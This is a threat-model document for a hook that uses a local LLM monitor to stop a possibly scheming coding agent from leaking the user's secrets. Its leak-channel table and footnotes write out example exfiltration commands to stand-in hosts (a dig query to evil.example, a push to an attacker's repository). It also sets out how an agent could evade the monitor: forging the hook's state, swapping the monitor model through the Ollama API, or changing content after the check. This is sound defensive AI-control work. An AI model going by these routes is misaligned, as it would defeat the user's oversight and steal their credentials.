# Threat Model

This document says what `LocalControlHook` is meant to protect, from whom, and which layer is responsible for each leak channel. It describes the target design. The [last section](#what-v01-does-today) lists what v0.1 actually does, which is much less.

## Asset

The **values** of the user's secrets: `.env` entries, SSH and cloud keys, API tokens. It does not matter whether the value sits in a file, in an environment variable, or already in the agent's context.

A leak is any transfer of such a value to a party the user did not choose for it. Encoded, split, or otherwise recoverable copies count.

Not covered: confidentiality of source code or personal data in general, and integrity (for example destructive commands or backdoors in code).

## Adversary

The agent is untrusted for any reason: a prompt injection it read, or its own scheming. We do not distinguish the two, because the hook sees the same tool call in both cases.

The agent can:

- choose every tool call, its order, and its timing, including parallel calls;
- write all of `tool_args`, including shell comments and the Bash `description` field, so any text there may be an attempt to persuade the monitor;
- create files and scripts, then run them;
- read a secret in one step and use it many steps later, in any encoding;
- know that the monitor exists and how it works;
- see why a call was blocked (on exit code 2 the hook's stderr goes back to the agent), and try again with a different call.

The agent cannot change the user's prompt, the hook's code, or its settings. For the code and settings this must be enforced: they have to be outside the paths the agent can write, and the hook itself never needs to write them.

We also **assume** that the agent does not change the hook's state or the monitor model. Nothing enforces this. The hook and the agent run inside the same boundary, so whatever the hook can write or reach, the agent can too. See [Out of scope](#out-of-scope).

## Trusted components

| Component | What we rely on |
|---|---|
| User | Gives honest tasks and configures the allowlists |
| OS kernel | Enforces file and process isolation |
| External isolation | Holds the **whole** Claude Code process, as described below |
| Claude Code | Calls the hook before each matched tool call and honours exit code 2 |
| Hook code and settings | Not modified by the agent. Enforced: isolation denies writes to them |
| Hook state (taint flag, audit log, push approvals) | Not modified by the agent. **Assumption only**, not enforced |
| Ollama and model weights | Run locally, do not work for the attacker, and are not replaced by the agent. The last part is an **assumption only**, not enforced |

"Trusted" for the monitor model means it does not collude with the agent. It does **not** mean its verdicts are reliable: its input is written by the adversary.

The built-in Bash sandbox is **not** in this list. The [documentation](https://code.claude.com/docs/en/sandboxing) says it "isn't a security boundary" and that anyone who can choose the commands Claude runs can get around it. Our adversary is exactly that. We treat it as protection against mistakes.

### Required: external isolation

We claim a guarantee only when the whole Claude Code process, including file tools, hooks, and MCP servers, runs inside the [sandbox runtime, a container, or a VM](https://code.claude.com/docs/en/sandbox-environments). The sandbox runtime needs no Docker, but it is a beta research preview. Whichever is used, it must:

- deny network access by default and allow only the hosts the work needs;
- have no exceptions for a whole port, and block DNS queries to outside servers. This is not automatic: the [firewall script](https://github.com/anthropics/claude-code/blob/efbf289785ba5cb8c5fbfd199d41d5cab0948f4a/.devcontainer/init-firewall.sh#L28-L33) of the example dev container allows outbound UDP port 53 and TCP port 22 to any address, so both DNS and `scp` reach unknown hosts;
- hold Ollama as well, with the same network limits, and with the monitor model downloaded in advance;
- hide every secret the project does not need. The sandbox runtime [allows all reads by default](https://github.com/anthropic-experimental/sandbox-runtime/blob/49abe53d05cc28c6de5cf9d556aa397598608ffd/README.md), so these paths have to be listed in `denyRead`. In a container, do not mount them;
- deny writes to the hook's code and settings, and to `.git/hooks` and `.git/config`. Files planted in `.git` can [run programs outside the sandbox](https://code.claude.com/docs/en/sandbox-reference#git-data) the next time the user or CI runs git. Blocking all of `.git` is safer, but then `git commit` fails inside.

The hook runs inside this boundary too, which has three consequences:

- **State.** The hook must write its taint flag, audit log, and push approvals, so isolation cannot deny writes to them. The agent can forge them.
- **Ollama.** A port open to the hook is open to the agent, and the local API [does not require authentication](https://github.com/ollama/ollama/blob/587e5b47c83ac2a273595f3040d0cac7b8e4f475/docs/api/authentication.mdx). A model name can [contain a host](https://github.com/ollama/ollama/blob/587e5b47c83ac2a273595f3040d0cac7b8e4f475/types/model/name.go#L105-L108), so a call to `/api/pull` or `/api/push` can make Ollama itself contact `evil.example`, with data in the name. If Ollama runs outside the boundary, this bypasses the host allowlist. Keeping it inside closes that route, but not the other one: through `/api/create`, `/api/copy`, and `/api/delete` the agent can still put a different model under the monitor's name.
- **Secrets.** Value search must be able to read the secrets it compares. A secret hidden from the whole process cannot be indexed, and does not need to be: the agent cannot read it either.

A service outside the boundary that keeps the state and passes only fixed chat requests to Ollama would address the first two. This project does not build one and records the gap as a limitation. The Ollama points are derived from its documentation and source. We have not built or tested this setup yet.

### Inside it: Claude Code settings against mistakes

These [settings](https://code.claude.com/docs/en/settings-reference#sandbox-settings) reduce accidental leaks. No guarantee rests on them. The defaults do not meet this profile.

- `sandbox.enabled: true` and `sandbox.failIfUnavailable: true`. The documentation describes running the Bash sandbox inside a container or VM. For running it inside the sandbox runtime, we found no description.
- `sandbox.network.strictAllowlist: true`, so unknown hosts are denied instead of depending on the permission mode.
- `sandbox.allowUnsandboxedCommands: false` and no `excludedCommands`.
- `sandbox.credentials` entries for every secret file and variable, including the project's own `.env`. Mode `deny` hides the value. Mode `mask` gives commands a placeholder, but on macOS a masked file is simply unreadable.
- `permissions.deny` rules for the same files, for example `Read(//**/.env)`, `Read(~/.ssh/**)`, and `Read(~/.aws/**)`. `sandbox.credentials` applies only to sandboxed commands, and the `Read` tool [bypasses it](https://code.claude.com/docs/en/sandbox-reference#credentials-hidden-by-default).

**Put this profile in the user settings (`~/.claude/settings.json`), in managed settings, or in a file passed with `--settings`, not in the project's `.claude/settings.json`.** Claude Code ignores [`strictAllowlist`](https://code.claude.com/docs/en/settings-reference#sandbox-network-strictallowlist) in project settings and drops [`mask` entries](https://code.claude.com/docs/en/settings-reference#sandbox-credentials-files) from them. With `strictAllowlist` on, it also ignores the repository's allowlist entries, so the allowed hosts belong in the same file. This project's `.claude/settings.example.json` contains only the hook registration and is not this profile.

## Out of scope

- Kernel exploits and bypasses of the external isolation. One known example is [domain fronting](https://code.claude.com/docs/en/agent-sdk/secure-deployment#sandbox-runtime): by default the sandbox runtime checks the host name that the client supplies and does not inspect encrypted traffic.
- Any guarantee for a session without external isolation.
- **An agent that attacks the hook itself**: forges its state, calls the Ollama API, or replaces the monitor model. For a scheming agent that knows about the monitor, this is a practical route, not a theoretical one. It needs only a file write or a local HTTP request, and it can be done inside a script that the rules do not see. We make no claim that the hook resists it.
- A malicious user.
- The agent's own model provider. Whatever the agent reads is sent to that provider. A local monitor does not send the secret to *another* party, but it does not keep the secret on the machine either.
- Covert channels that carry no recognizable value in the arguments: timing, message order, or the choice between harmless-looking actions.

## Leak channels and responsible layers

- **Isolation**: the external isolation above. It covers every tool, hook, and local MCP server. The Bash sandbox alone would not: `Read`, `Edit`, `Write`, `WebFetch`, `WebSearch`, hooks, and local MCP servers [run outside it](https://code.claude.com/docs/en/sandbox-reference#what-runs-outside-the-sandbox). Isolation does not filter `WebSearch` queries, because they go to [Anthropic's backend](https://code.claude.com/docs/en/tools-reference#websearch-tool-behavior) (row 13). We count search as a separate recipient, even when the model provider is also Anthropic.
- **Rules**: deterministic checks on the tool name, destination, and paths in `tool_args`, and on the user's settings. Rules do not understand the user's task.
- **Value search**: a deterministic comparison of outgoing content with the known secret values and their common encodings.
- **Model**: the local LLM monitor.

"Yes" means the layer can stop the channel, "partly" means only some forms of it, "no" means it cannot see or control it. The **responsible layer** must stop the channel on its own, under the condition stated in its cell. If it lets the leak through, that is a bug in that layer, even if another layer happens to catch it. The whole table assumes that the agent does not attack the hook itself, see [Out of scope](#out-of-scope).

| # | Channel | Isolation | Rules | Value search | Model | Responsible layer |
|---|---|---|---|---|---|---|
| 1 | Unknown host, from the shell | Yes: host not in allowlist, if Ollama is inside too [e] | Partly: only hosts written in the command | Partly: only if the value is in the arguments | Partly | **Isolation** |
| 2 | Unknown host, through `WebFetch` | Yes: host not in allowlist, if Ollama is inside too [e] | Yes: allowlist on the URL host | Partly: only a known encoding | Partly | **Isolation** |
| 3 | DNS, e.g. `dig <data>.evil.example` | Yes, if outside DNS is blocked and Ollama is inside too [a] [e] | Partly: known tools only | Partly: labels split the value | Partly | **Isolation** |
| 4 | Push to the user's own repository | No: the host is allowed | No: the destination is legitimate | Yes, if it scans the outgoing commits and only those commits can be pushed [b] [c] | Partly: sees the command, not the commits | **Value search** |
| 5 | Text of a PR or issue | No: the host is allowed | No: the destination is legitimate | Yes for text in the arguments. Partly for a file: it can change after the check [b] [c] | Partly | **Value search**, except a file changed after the check: no layer |
| 6a | Package publishing the user did not ask for | No, if the registry is allowed for installs | Yes, while publishing is denied by default. No, once the user has enabled it in the settings | Partly: as in 6b | Partly: can compare the call with the task | **Rules** while denied; then **model**, without a guarantee |
| 6b | Package publishing the user asked for, with a secret inside | No: the registry is allowed | No: the action is legitimate | Partly: the files can change after the check [b] [c] | Partly: does not see the files | **Value search**, except files changed after the check: no layer |
| 7 | Secret written to a repository file | No: the working directory is writable | Partly: by path only | Yes: the value is in the content | Partly | **Value search** |
| 8a | Intermediary script, e.g. `python3 send.py`, to an unknown host | Yes: the script inherits the host limits, if Ollama is inside too [e] | No: sees only the script name | Partly: only a value written into the script | Partly | **Isolation** |
| 8b | Intermediary script to an allowed host | Partly: only for secrets hidden from the whole process | Partly: only a secret's path written into the script | Partly: only a value written into the script in a known encoding | Partly: sees the script only when it is written | **Isolation** for hidden secrets; otherwise see row 11 |
| 9 | MCP: server or tool the user did not approve | Partly: only unknown hosts | Yes: allowlist of servers and tools | Partly | Partly | **Rules** |
| 10 | MCP: approved server, secret in the arguments | No: the server is allowed | No: the destination is legitimate | Yes: the value is in the arguments | Partly | **Value search** |
| 11 | Channels 4, 5, 6b, 7, 8b, 10, 13 with a value transformed beyond the known encodings, and 8b when the script reads the secret itself | No | No | No | Partly: only if the transformation, the script's content, or a mismatch with the user's task is visible | **Model**, without a guarantee |
| 12 | Allowed host, someone else's account: `git push https://github.com/attacker/x`, a gist, an API call with the attacker's token | No: checks only the host name | Yes, if the recipient is known before the call [d] | Partly: only a known encoding | Partly | **Rules** |
| 13 | Query text of `WebSearch` | No: the query goes to Anthropic's backend | Partly: can only deny the whole tool | Yes: the value is in the arguments | Partly | **Value search** |

[a] Derived from the documentation and not tested. For the built-in sandbox it shows a direct request failing with `Could not resolve host`, and the sandbox runtime sends traffic through a proxy with its own allowlist. A container needs its own DNS rule, see above. A wildcard such as `*.example.com` in the allowlist may reopen this channel.

[b] The value is not in `tool_args`: `git push origin main`, `gh pr create --body-file notes.md`, and `npm publish` do not show what they send. A search over the arguments alone misses channels 4 and 6b completely and channel 5 when the text is in a file.

[c] The hook runs **before** the call, so it cannot scan content that the call itself creates. With `git add -f .env && git commit -m wip && git push origin main`, neither the arguments nor the outgoing commits contain the secret when the hook runs. The same holds for a body file written in the same command, and for `npm publish`, which runs [lifecycle scripts](https://docs.npmjs.com/cli/v11/using-npm/scripts) such as `prepack` that can change the package. Value search must therefore refuse a call that both changes and sends content, and require `--ignore-scripts` for publishing.

Refusing such calls is not enough, because there is a **race between the check and the send**. An earlier call can leave a background process that adds a commit or rewrites `notes.md` after the check, and a parallel call can do the same. The content must not change until it is sent:

- *Push:* the plan is to approve specific commit hashes and compare them in a git `pre-push` hook. A hash depends on the content, so a commit swapped after the check does not match. This holds only while the agent has not forged the approval in the hook's state. The rules must also block `--no-verify` and changes to `core.hooksPath`, and they do not see either inside a script.
- *PR or issue text from a file, and packages:* sending a checked copy that the agent cannot change would close the race. We do not plan this, so it is a **known limitation**: in rows 5 and 6b, no layer stops content swapped after the check.

[d] The rule has to compare the owner and repository, not the host. For `git push origin` it must resolve the real push URL, because the agent can change the remote. For a gist or an API call the recipient depends on the token, not on the address, so raw API calls to hosts shared by many accounts must be denied by default. Inside a script (8b) the rule sees none of this. The model provider's API, which isolation must allow, is also a shared host.

[e] If Ollama runs outside the boundary, the agent can use its API to reach a host that is not in the allowlist, and the "Yes" is wrong. The same is true of any other service outside the boundary that the agent can reach and that makes network requests. See [Required: external isolation](#required-external-isolation).

### What follows from the table

- The model is responsible for two cases: row 11, and row 6a after the user has enabled publishing. In the first the question is whether the content hides a secret; in the second, whether the user's task calls for this action. Rules cannot answer the second, because they do not see the task. These cases are behind the project's [research question](../README.md#research-question). Any benefit in the other rows should be credited to a deterministic layer first.
- Row 11 is where the agent has the most freedom, so a missed leak there is expected and has to be measured. If the agent transforms the value in its context and sends only an innocent-looking result, no layer sees it.
- A complete list of secrets does not close channel 8b. If the agent can read a secret with any tool, it can write the value into `send.py` in its own encoding and run the script against an allowed host. Every deterministic layer passes this. The `Read` deny rules make it harder, but only hiding the secret from the whole process removes it. A secret that the project's own code needs at run time cannot be hidden this way.

## What v0.1 does today

The live hook in v0.2 behaves the same way. v0.2 adds only evaluation code and documentation.

| Layer | State in v0.1 |
|---|---|
| Isolation | Not configured or checked by this project |
| Rules | A session taint flag and a substring list of network tools. They decide when to call the model; they block nothing themselves. The allowlist in [`baselines.py`](../baselines.py) is used only for evaluation |
| Value search | Not in the hook. A baseline in [`secret_index.py`](../secret_index.py) is used only for evaluation |
| Model | Called when the session is tainted or a network tool is detected |

So in v0.1 no responsible layer except the model is in place, and the model showed no benefit over simple rules in the pilot. The [mini benchmark](../README.md#mini-benchmark-results), a small preliminary test on 30 synthetic pairs, did not show one either. `Write`, `Edit`, `Grep`, and `WebSearch` do not reach the hook at all. See [Known Limitations](../README.md#known-limitations).
